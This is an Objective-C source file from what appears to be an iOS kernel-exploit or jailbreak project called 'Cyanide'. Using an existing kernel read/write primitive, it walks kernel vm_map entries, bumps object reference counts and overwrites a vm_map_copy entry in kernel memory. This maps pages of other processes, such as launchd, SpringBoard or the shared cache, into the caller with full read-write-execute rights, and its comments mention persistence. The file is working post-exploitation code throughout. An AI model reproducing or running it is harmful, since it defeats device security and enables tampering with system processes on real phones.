//
//  vm.m
//  Cyanide
//
//  Created by seo on 3/29/26.
//

#import <Foundation/Foundation.h>
#import "RemoteCall.h"
#import "vm.h"
#import "../kexploit/krw.h"
#import "../kexploit/offsets.h"
#import "../kexploit/kutils.h"
#import "../kexploit/kexploit_opa334.h"
#import "../kexploit/xpaci.h"

#define VM_PAGE_PACKED_PTR_BITS                         31
#define VM_PAGE_PACKED_PTR_SHIFT                        6
#define VM_KERNEL_POINTER_SIGNIFICANT_BITS              38
#define PAGE_MASK_K         (PAGE_SIZE - 1ULL)

extern kern_return_t mach_vm_allocate(task_t task, mach_vm_address_t *addr, mach_vm_size_t size, int flags);
extern kern_return_t mach_vm_deallocate(task_t task, mach_vm_address_t addr, mach_vm_size_t size);
extern kern_return_t mach_vm_map(vm_map_t target_task, mach_vm_address_t *address, mach_vm_size_t size, mach_vm_offset_t mask, int flags, mem_entry_name_port_t object, memory_object_offset_t offset, boolean_t copy, vm_prot_t cur_protection, vm_prot_t max_protection, vm_inherit_t inheritance);

uint64_t vm_map_get_header(uint64_t vm_map_ptr)
{
    return vm_map_ptr + off_vm_map_hdr;
}

static uint64_t vm_read_kernel_link(uint64_t addr)
{
    return kutils_decode_kernel_ptr(kread64(addr));
}

uint64_t vm_map_header_get_first_entry(uint64_t vm_header_ptr)
{
    return vm_read_kernel_link(vm_header_ptr + off_vm_map_header_links_next);
}

uint64_t vm_map_entry_get_next_entry(uint64_t vm_entry_ptr)
{
    return vm_read_kernel_link(vm_entry_ptr + off_vm_map_entry_links_next);
}

uint32_t vm_header_get_nentries(uint64_t vm_header_ptr)
{
    return kread32(vm_header_ptr + off_vm_map_header_nentries);
}

void vm_entry_get_range(uint64_t vm_entry_ptr, uint64_t *start_address_out, uint64_t *end_address_out)
{
    uint64_t range[2];
    kreadbuf(vm_entry_ptr + 0x10, &range[0], sizeof(range));
    if (start_address_out) *start_address_out = range[0];
    if (end_address_out) *end_address_out = range[1];
}

void vm_map_iterate_entries(uint64_t vm_map_ptr, void (^itBlock)(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop))
{
    uint64_t header = vm_map_get_header(vm_map_ptr);
    uint64_t entry = vm_map_header_get_first_entry(header);
    uint64_t numEntries = vm_header_get_nentries(header);

    while (entry != 0 && entry != header && numEntries > 0) {
        uint64_t start = 0, end = 0;
        vm_entry_get_range(entry, &start, &end);

        BOOL stop = NO;
        itBlock(start, end, entry, &stop);
        if (stop) break;

        entry = vm_map_entry_get_next_entry(entry);
        numEntries--;
    }
}

uint64_t vm_map_find_entry(uint64_t vm_map_ptr, uint64_t address)
{
    __block uint64_t found_entry = 0;
    vm_map_iterate_entries(vm_map_ptr, ^(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop) {
        if (address >= start && address < end) {
            found_entry = entry;
            *stop = YES;
        }
    });
    return found_entry;
}

bool VM_PACKING_IS_BASE_RELATIVE(struct VmPackingParams *p)
{
    return (p->vmpp_bits + p->vmpp_shift) <= VM_KERNEL_POINTER_SIGNIFICANT_BITS;
}

uint64_t vm_unpack_pointer(uint64_t packed, struct VmPackingParams *params)
{
    if (!params->vmpp_base_relative)
    {
        int64_t addr = (int64_t)packed;
        addr <<= (64 - params->vmpp_bits);
        addr >>= (64 - params->vmpp_bits - params->vmpp_shift);
        return (uint64_t)addr;
    }
    if (packed)
    {
        return (packed << params->vmpp_shift) + params->vmpp_base;
    }
    return 0;
}

uint64_t vm_pack_pointer(uint64_t ptr, struct VmPackingParams *params)
{
    if (!params->vmpp_base_relative)
    {
        return ptr >> params->vmpp_shift;
    }
    if (ptr)
    {
        return (ptr - params->vmpp_base) >> params->vmpp_shift;
    }
    return 0;
}

uint64_t VME_OFFSET(uint64_t vme_offset_raw)
{
    return vme_offset_raw << 12;
}

// iOS 27 (24A446) compacted vm_map_entry: vm_map_store is 8 bytes, putting the
// object/context union at +0x28, alias/offset at +0x30 and the flags word at
// +0x38. Older builds keep the 0x18-byte store (union +0x38, alias +0x40,
// flags +0x48) and a 32-bit packed object pointer. All VM consumers go through
// these helpers so one binary handles both layouts.
static inline uint32_t vm_entry_union_off(void)
{
    return off_vm_map_entry_vme_object_or_delta - 4;
}

static inline uint32_t vm_entry_flags_off(void)
{
    return off_vm_map_entry_vme_alias + 8;
}

static inline bool vm_entry_full_object_ptr_layout(void)
{
    return off_vm_map_entry_vme_object_or_delta == 0x2c;
}

static void vm_entry_decode(const uint8_t *buf,
                            uint64_t *startOut, uint64_t *endOut,
                            bool *isSubmapOut, uint32_t *protectionOut,
                            uint64_t *objectOut, uint64_t *objectOffsetOut)
{
    uint64_t start = 0, end = 0;
    memcpy(&start, buf + 0x10, sizeof(start));
    memcpy(&end, buf + 0x18, sizeof(end));

    uint32_t unionOff = vm_entry_union_off();
    bool isSub = false;
    uint64_t object = 0;

    if (vm_entry_full_object_ptr_layout()) {
        // 27.0: entry+0x28 is a 64-bit tagged pointer:
        //   0 = VM_OBJECT_NULL (unfaulted anon), 1 = kernel_object sentinel,
        //   tag 0 = vm_object*, tag 3 = submap | 3.
        uint64_t raw = 0;
        memcpy(&raw, buf + unionOff, sizeof(raw));
        uint64_t tag = raw & 3ULL;
        if (tag == 3) {
            isSub = true;
        } else if (tag == 0 && raw != 0) {
            object = raw & ~3ULL;
            if (!is_kaddr_valid(object))
                object = xpaci(object);
        }
    } else {
        uint32_t unionWord = 0;
        memcpy(&unionWord, buf + unionOff, sizeof(unionWord));
        isSub = ((unionWord >> 1) & 1) != 0;
        if (!isSub) {
            uint32_t packed = 0;
            memcpy(&packed, buf + off_vm_map_entry_vme_object_or_delta,
                   sizeof(packed));
            struct VmPackingParams params = {0};
            params.vmpp_base  = VM_MIN_KERNEL_ADDRESS;
            params.vmpp_bits  = VM_PAGE_PACKED_PTR_BITS;
            params.vmpp_shift = VM_PAGE_PACKED_PTR_SHIFT;
            params.vmpp_base_relative =
                VM_PACKING_IS_BASE_RELATIVE(&params) ? 1 : 0;
            object = vm_unpack_pointer((uint64_t)packed, &params);
        }
    }

    // Raw alias/offset word: low 12 bits alias, high bits hold the object
    // offset directly in bytes (& ~0xfff), matching lara's verified 27.0
    // layout and the kernel's VME_OFFSET((word) << 12) semantics.
    uint64_t aliasWord = 0;
    memcpy(&aliasWord, buf + off_vm_map_entry_vme_alias, sizeof(aliasWord));
    uint64_t objectOffset = aliasWord & ~0xFFFULL;

    uint32_t flags = 0;
    memcpy(&flags, buf + vm_entry_flags_off(), sizeof(flags));

    if (startOut) *startOut = start;
    if (endOut) *endOut = end;
    if (isSubmapOut) *isSubmapOut = isSub;
    if (protectionOut) {
        // 27.0 flags moved: prot bits 4..6, maxprot bits 8..11.
        *protectionOut = vm_entry_full_object_ptr_layout()
            ? ((flags >> 4) & 0x7)
            : ((flags >> 7) & 0x7);
    }
    if (objectOut) *objectOut = object;
    if (objectOffsetOut) *objectOffsetOut = objectOffset;
}

struct VMObject vm_get_object(uint64_t map, uint64_t address)
{
    struct VMObject result = {0};

    uint64_t entryAddr = vm_map_find_entry(map, address);
    if (!entryAddr) {
        printf("[%s:%d] vm_map_find_entry failed\n", __FUNCTION__, __LINE__);
        return result;
    }

    uint32_t need = vm_entry_flags_off() + 4;
    if (need < 0x40) need = 0x40;
    if (need > 0x60) need = 0x60;
    uint8_t entryBuf[0x60] = {0};
    kreadbuf(entryAddr, entryBuf, need);

    uint64_t start = 0, end = 0, vmeObject = 0, objectOffs = 0;
    bool isSub = false;
    uint32_t prot = 0;
    vm_entry_decode(entryBuf, &start, &end, &isSub, &prot,
                    &vmeObject, &objectOffs);
    if (isSub || !is_kaddr_valid(vmeObject)) {
        printf("[%s:%d] invalid VM object 0x%llx for user address 0x%llx\n",
               __FUNCTION__, __LINE__,
               (unsigned long long)vmeObject,
               (unsigned long long)address);
        return result;
    }

    uint64_t entryOffs = address - start + objectOffs;

    result.vmAddress    = address;
    result.address      = vmeObject;
    result.objectOffset = objectOffs;
    result.entryOffset  = entryOffs;

    return result;
}
 

static struct VMShmem vm_create_shmem_with_object_len(struct VMObject *object, uint64_t len, bool capToObject);

struct VMShmem vm_create_shmem_with_object(struct VMObject *object)
{
    return vm_create_shmem_with_object_len(object, PAGE_SIZE, true);
}

static bool vm_copy_entry_matches(uint64_t entryAddr,
                                   uint64_t localAddr, uint64_t roundedSize)
{
    if (!is_kaddr_valid(entryAddr)) return false;
    uint8_t buf[0x40] = {0};
    uint64_t errorsBefore = krw_op_error_count();
    kreadbuf(entryAddr, buf, sizeof(buf));
    if (krw_op_error_count() != errorsBefore) return false;

    uint64_t start = 0, end = 0;
    memcpy(&start, buf + 0x10, sizeof(start));
    memcpy(&end, buf + 0x18, sizeof(end));
    if (start >= end) return false;
    if (start > localAddr || end < localAddr + roundedSize) return false;
    if (end - start > (1ULL << 40)) return false;

    uint32_t unionOff = vm_entry_union_off();
    uint32_t unionWord = 0;
    memcpy(&unionWord, buf + unionOff, sizeof(unionWord));
    if ((unionWord >> 1) & 1) return false;
    return true;
}

// The named entry's backing vm_map_copy layout moved in iOS 27 (c_u / the
// fields around it no longer sit at the older fixed offsets). Read each small
// structure once and select the entry pointer whose [start,end) range actually
// contains the local allocation we just registered: no hardcoded copy offset
// can silently pick a size/offset field as a pointer.
static uint64_t vm_find_copy_entry(uint64_t namedEntry,
                                   uint64_t localAddr, uint64_t roundedSize,
                                   uint64_t *copyOut)
{
    if (!is_kaddr_valid(namedEntry)) return 0;

    // Verified 27.0 layout (lara-f2, 24A435): named_entry+0x10 is backing.copy,
    // and vm_map_copy+0x00 is the first vm_map_entry* (not +0x20, which is the
    // copy size). Use it first so a valid entry is found in two reads.
    if (vm_entry_full_object_ptr_layout()) {
        uint64_t copy = vm_read_kernel_link(namedEntry + off_vm_named_entry_backing_copy);
        if (is_kaddr_valid(copy)) {
            uint64_t entry = vm_read_kernel_link(copy + 0x00);
            if (is_kaddr_valid(entry)) {
                if (copyOut) *copyOut = copy;
                return entry;
            }
        }
    }

    uint8_t namedBuf[0x40] = {0};
    uint64_t namedErrors = krw_op_error_count();
    kreadbuf(namedEntry, namedBuf, sizeof(namedBuf));
    if (krw_op_error_count() != namedErrors) return 0;

    const uint32_t namedOffsets[] = {
        off_vm_named_entry_backing_copy, 0x10, 0x8, 0x18, 0x20, 0x28, 0x30, 0x38
    };
    const uint32_t copyOffsets[] = {
        0x00, 0x20, 0x8, 0x28, 0x30, 0x18, 0x38, 0x40, 0x10
    };

    for (size_t i = 0; i < sizeof(namedOffsets) / sizeof(namedOffsets[0]); i++) {
        uint64_t copy = 0;
        memcpy(&copy, namedBuf + namedOffsets[i], sizeof(copy));
        if (!is_kaddr_valid(copy)) {
            copy = xpaci(copy);
            if (!is_kaddr_valid(copy)) continue;
        }
        uint8_t copyBuf[0x48] = {0};
        uint64_t copyErrors = krw_op_error_count();
        kreadbuf(copy, copyBuf, sizeof(copyBuf));
        if (krw_op_error_count() != copyErrors) continue;

        for (size_t j = 0; j < sizeof(copyOffsets) / sizeof(copyOffsets[0]); j++) {
            uint64_t entry = 0;
            memcpy(&entry, copyBuf + copyOffsets[j], sizeof(entry));
            if (!is_kaddr_valid(entry)) {
                entry = xpaci(entry);
                if (!is_kaddr_valid(entry)) continue;
            }
            if (vm_copy_entry_matches(entry, localAddr, roundedSize)) {
                if (copyOut) *copyOut = copy;
                return entry;
            }
        }
    }
    return 0;
}

// As above, for `len` bytes (a page multiple) instead of one page.
// capToObject: keep the mapping inside the size the object reports. Off only
// for a caller that knows the range is valid from elsewhere: a vnode object
// can report far less than its file (SFUI.ttf: 16 KB for 8.3 MB) while every
// page of it faults in fine through the file's own mapping.
static struct VMShmem vm_create_shmem_with_object_len(struct VMObject *object, uint64_t len, bool capToObject)
{
    struct VMShmem shmem = {0};
    if (!object || !is_kaddr_valid(object->address)) {
        printf("[%s:%d] invalid VM object 0x%llx\n",
               __FUNCTION__, __LINE__,
               object ? (unsigned long long)object->address : 0);
        return shmem;
    }
    
    uint64_t objectSize = mach_vm_round_page(
        kread64(object->address + off_vm_object_vo_un1_vou_size));

    // The local region is scaffolding, not a copy. All that is ever mapped is a
    // single page, at object->entryOffset (see the mach_vm_map below) -- the
    // allocation only has to be long enough for the named entry's range to
    // contain that page. Sizing it to the whole remote object made mapping a
    // page of the dyld shared cache ask for an 8 GB local allocation, which
    // cannot be satisfied; that is why the launchd persistence anchor failed
    // every time on iOS 17 while SpringBoard, whose objects are small, worked.
    uint64_t roundedSize = mach_vm_round_page(object->entryOffset + len);
    if (capToObject && objectSize && roundedSize > objectSize) roundedSize = objectSize;
 
    mach_vm_address_t localAddr = 0;
    kern_return_t ret = mach_vm_allocate(mach_task_self_, &localAddr, roundedSize, VM_FLAGS_ANYWHERE);
    if (ret != KERN_SUCCESS) {
        // Should now be rare: the allocation is sized to the mapped page, not
        // the whole object. Keep the detail in case it ever fails again.
        printf("[%s:%d] mach_vm_allocate failed: %s (vmAddr=%#llx object=%#llx "
               "alloc=%#llx (object=%#llx) objectOffset=%#llx entryOffset=%#llx)\n",
               __FUNCTION__, __LINE__, mach_error_string(ret),
               (unsigned long long)object->vmAddress,
               (unsigned long long)object->address,
               (unsigned long long)roundedSize,
               (unsigned long long)objectSize,
               (unsigned long long)object->objectOffset,
               (unsigned long long)object->entryOffset);
        return shmem;
    }
 
    mach_port_t memoryObject = MACH_PORT_NULL;
    memory_object_size_t entrySize = roundedSize;
    ret = mach_make_memory_entry_64(mach_task_self_, &entrySize, (memory_object_offset_t)localAddr, VM_PROT_READ | VM_PROT_WRITE, &memoryObject, MACH_PORT_NULL);
    if (ret != KERN_SUCCESS) {
        printf("[%s:%d] mach_make_memory_entry_64 failed: %s\n", __FUNCTION__, __LINE__, mach_error_string(ret));
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
 
    // Each hop below feeds the next read and, ultimately, the ref_count bump
    // and the zone-element write at nextAddr. A failed read zero-fills, so an
    // unchecked chain would end in a write through a garbage pointer. Validate
    // every hop and back out (releasing the entry and the scaffolding) instead.
    uint64_t shmemNamedEntry = task_get_ipc_port_kobject(task_self(), memoryObject);
    if (!is_kaddr_valid(shmemNamedEntry)) {
        printf("[%s:%d] invalid named entry %#llx\n", __FUNCTION__, __LINE__,
               (unsigned long long)shmemNamedEntry);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
    uint64_t shmemVMCopyAddr = 0;
    uint64_t nextAddr = vm_find_copy_entry(shmemNamedEntry, localAddr,
                                           roundedSize, &shmemVMCopyAddr);
    if (!is_kaddr_valid(nextAddr)) {
        printf("[%s:%d] could not locate copy entry (named=%#llx local=%#llx "
               "size=%#llx)\n", __FUNCTION__, __LINE__,
               (unsigned long long)shmemNamedEntry,
               (unsigned long long)localAddr,
               (unsigned long long)roundedSize);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }

    uint32_t aliasOff = off_vm_map_entry_vme_alias;
    uint32_t flagsOff = vm_entry_flags_off();
    uint32_t writeLen = flagsOff + 4;
    if (writeLen < 0x40) writeLen = 0x40;
    if (writeLen > 0x60) writeLen = 0x60;
    uint8_t entryBuf[0x60] = {0};
    // A failed read zero-fills, and zeros pass the submap/kernel-object check
    // below -- then the patched copy would be written back over the real
    // entry. Bail out unless every read of the entry succeeded.
    uint64_t errorsBefore = krw_op_error_count();
    kreadbuf(nextAddr, entryBuf, writeLen);
    if (krw_op_error_count() != errorsBefore) {
        printf("[%s:%d] copy entry read failed at %#llx — not mapping\n", __FUNCTION__, __LINE__,
               (unsigned long long)nextAddr);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }

    uint32_t unionOff = vm_entry_union_off();
    uint32_t flags = 0;
    memcpy(&flags, entryBuf + flagsOff, sizeof(flags));
    if (vm_entry_full_object_ptr_layout()) {
        uint64_t raw = 0;
        memcpy(&raw, entryBuf + unionOff, sizeof(raw));
        if (raw == 0 || (raw & 3ULL) != 0) {
            printf("[%s:%d] copy entry has no direct vm_object (raw=%#llx)\n",
                   __FUNCTION__, __LINE__, (unsigned long long)raw);
            mach_port_deallocate(mach_task_self_, memoryObject);
            mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
            return shmem;
        }
    } else {
        uint32_t unionWord = 0;
        memcpy(&unionWord, entryBuf + unionOff, sizeof(unionWord));
        bool isSub = ((unionWord >> 1) & 1) != 0;
        bool isKernelObject = ((flags >> 31) & 1) != 0;
        if (isKernelObject || isSub) {
            printf("[%s:%d] Entry cannot be a submap or kernel object\n", __FUNCTION__, __LINE__);
            mach_port_deallocate(mach_task_self_, memoryObject);
            mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
            return shmem;
        }
    }

    // Account for the extra reference the patched copy entry below is about to
    // hold on this object. The kernel keeps its page accounting in the same
    // 32-byte write window, so bump the count only while it is holding still --
    // see kadjust32_stable(). If it will not settle, back out instead of
    // guessing: a ref_count left too low frees the object out from under
    // whoever else has it mapped.
    if (!kadjust32_stable(object->address + off_vm_object_ref_count,
                          +1, NULL, NULL)) {
        printf("[%s:%d] refusing to map: ref_count at %#llx would not settle\n",
               __FUNCTION__, __LINE__,
               (unsigned long long)(object->address + off_vm_object_ref_count));
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }

    if (vm_entry_full_object_ptr_layout()) {
        uint64_t val = object->address & ~3ULL;
        memcpy(entryBuf + unionOff, &val, sizeof(val));
    } else {
        struct VmPackingParams params = {0};
        params.vmpp_base  = VM_MIN_KERNEL_ADDRESS;
        params.vmpp_bits  = VM_PAGE_PACKED_PTR_BITS;
        params.vmpp_shift = VM_PAGE_PACKED_PTR_SHIFT;
        params.vmpp_base_relative = VM_PACKING_IS_BASE_RELATIVE(&params) ? 1 : 0;
        uint32_t packedPointer = (uint32_t)vm_pack_pointer(object->address, &params);
        memcpy(entryBuf + off_vm_map_entry_vme_object_or_delta,
               &packedPointer, sizeof(packedPointer));
    }

    uint64_t aliasWord = 0;
    memcpy(&aliasWord, entryBuf + aliasOff, sizeof(aliasWord));
    // The alias/offset word stores the object offset directly in bytes with
    // the low 12 alias bits preserved (verified 27.0 layout; old <<12 stored a
    // 4096x-too-large offset and broke non-zero-offset pages).
    aliasWord = (aliasWord & 0xFFFULL) |
                (object->objectOffset & ~0xFFFULL);
    memcpy(entryBuf + aliasOff, &aliasWord, sizeof(aliasWord));

    if (!kwrite_zone_element(nextAddr, entryBuf, writeLen)) {
        // Don't map it. The reference taken above is deliberately KEPT: the
        // entry may already point at the object (partial write), and dropping
        // the reference could free the object under it. A leaked reference
        // is harmless; a missing one is a use-after-free.
        printf("[%s:%d] copy entry write failed at %#llx — not mapping\n", __FUNCTION__, __LINE__,
               (unsigned long long)nextAddr);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
 
    mach_vm_address_t mappedAddr = 0;
    vm_prot_t curProt = VM_PROT_ALL | VM_PROT_IS_MASK;
    vm_prot_t maxProt = VM_PROT_ALL | VM_PROT_IS_MASK;
 
    ret = mach_vm_map(mach_task_self_, &mappedAddr, len, 0,
                       VM_FLAGS_ANYWHERE, memoryObject,
                       (memory_object_offset_t)object->entryOffset,
                       FALSE, curProt, maxProt, VM_INHERIT_NONE);
    if (ret != KERN_SUCCESS) {
        printf("[%s:%d] mach_vm_map failed: %s (len=%#llx entryOffset=%#llx entry=%#llx object size=%#llx)\n",
               __FUNCTION__, __LINE__, mach_error_string(ret), (unsigned long long)len,
               (unsigned long long)object->entryOffset, (unsigned long long)roundedSize, (unsigned long long)objectSize);
        mappedAddr = 0;
    }
 
    ret = mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
    if (ret != KERN_SUCCESS)
        printf("[%s:%d] mach_vm_deallocate failed: %s\n", __FUNCTION__, __LINE__, mach_error_string(ret));
 
    shmem.port          = (uint64_t)memoryObject;
    shmem.remoteAddress = object->vmAddress;
    shmem.localAddress  = (uint64_t)mappedAddr;
    shmem.used          = (mappedAddr != 0);
 
    return shmem;
}

struct VMShmem vm_map_remote_page(uint64_t vmMap, uint64_t address)
{
    struct VMShmem shmem = {0};
    struct VMObject vmObject = vm_get_object(vmMap, address);
    if (!vmObject.address)
    {
        printf("[%s:%d] Failed to get VM object for 0x%llx\n", __FUNCTION__, __LINE__, (unsigned long long)address);
        return shmem;
    }
 
    return vm_create_shmem_with_object(&vmObject);
}

// Entry facts for walking another task's map without re-searching it per
// page (vm_map_remote_page looks the address up from the first entry every
// time). NO when the entry can't be read.
bool vm_map_entry_info(uint64_t entryAddr, struct VMEntryInfo *out)
{
    if (!out || !is_kaddr_valid(entryAddr)) return false;
    uint32_t need = vm_entry_flags_off() + 4;
    if (need < 0x40) need = 0x40;
    if (need > 0x60) need = 0x60;
    uint8_t entryBuf[0x60] = {0};
    uint64_t errorsBefore = krw_op_error_count();
    kreadbuf(entryAddr, entryBuf, need);
    if (krw_op_error_count() != errorsBefore) return false;

    uint64_t start = 0, end = 0, object = 0, offset = 0;
    bool isSub = false;
    uint32_t prot = 0;
    vm_entry_decode(entryBuf, &start, &end, &isSub, &prot, &object, &offset);

    out->start = start;
    out->end = end;
    out->isSubmap = isSub;
    out->protection = prot;
    out->offset = offset;
    out->object = isSub ? 0 : object;
    if (out->object && !is_kaddr_valid(out->object)) out->object = 0;
    return true;
}

bool vm_map_entry_needs_fault(uint64_t vmMap, uint64_t address, uint32_t *out_prot)
{
    if (!vm_entry_full_object_ptr_layout()) return false;
    uint64_t entryAddr = vm_map_find_entry(vmMap, address);
    if (!entryAddr) return false;
    uint32_t unionOff = vm_entry_union_off();
    uint64_t raw = 0;
    kreadbuf(entryAddr + unionOff, &raw, sizeof(raw));
    if (raw != 0) return false;
    if (out_prot) {
        uint32_t flags = kread32(entryAddr + vm_entry_flags_off());
        *out_prot = (flags >> 4) & 0x7;
    }
    return true;
}

struct VMShmem vm_map_object_range(uint64_t object, uint64_t objectOffset, uint64_t len)
{
    // Absolute object offset with a zero entry offset: the copy entry is
    // patched with vme_offset = objectOffset (0 here), so the mapping offset
    // alone selects the bytes.
    struct VMObject o = { .vmAddress = 0, .address = object, .objectOffset = 0, .entryOffset = objectOffset };
    return vm_create_shmem_with_object_len(&o, len, true);
}

struct VMShmem vm_map_file_object_range(uint64_t object, uint64_t objectOffset, uint64_t len)
{
    struct VMObject o = { .vmAddress = 0, .address = object, .objectOffset = 0, .entryOffset = objectOffset };
    return vm_create_shmem_with_object_len(&o, len, false);
}

void vm_shmem_release(struct VMShmem *shmem, uint64_t len)
{
    if (!shmem) return;
    if (shmem->localAddress) mach_vm_deallocate(mach_task_self_, (mach_vm_address_t)shmem->localAddress, len);
    if (shmem->port) mach_port_deallocate(mach_task_self_, (mach_port_name_t)shmem->port);
    memset(shmem, 0, sizeof(*shmem));
}

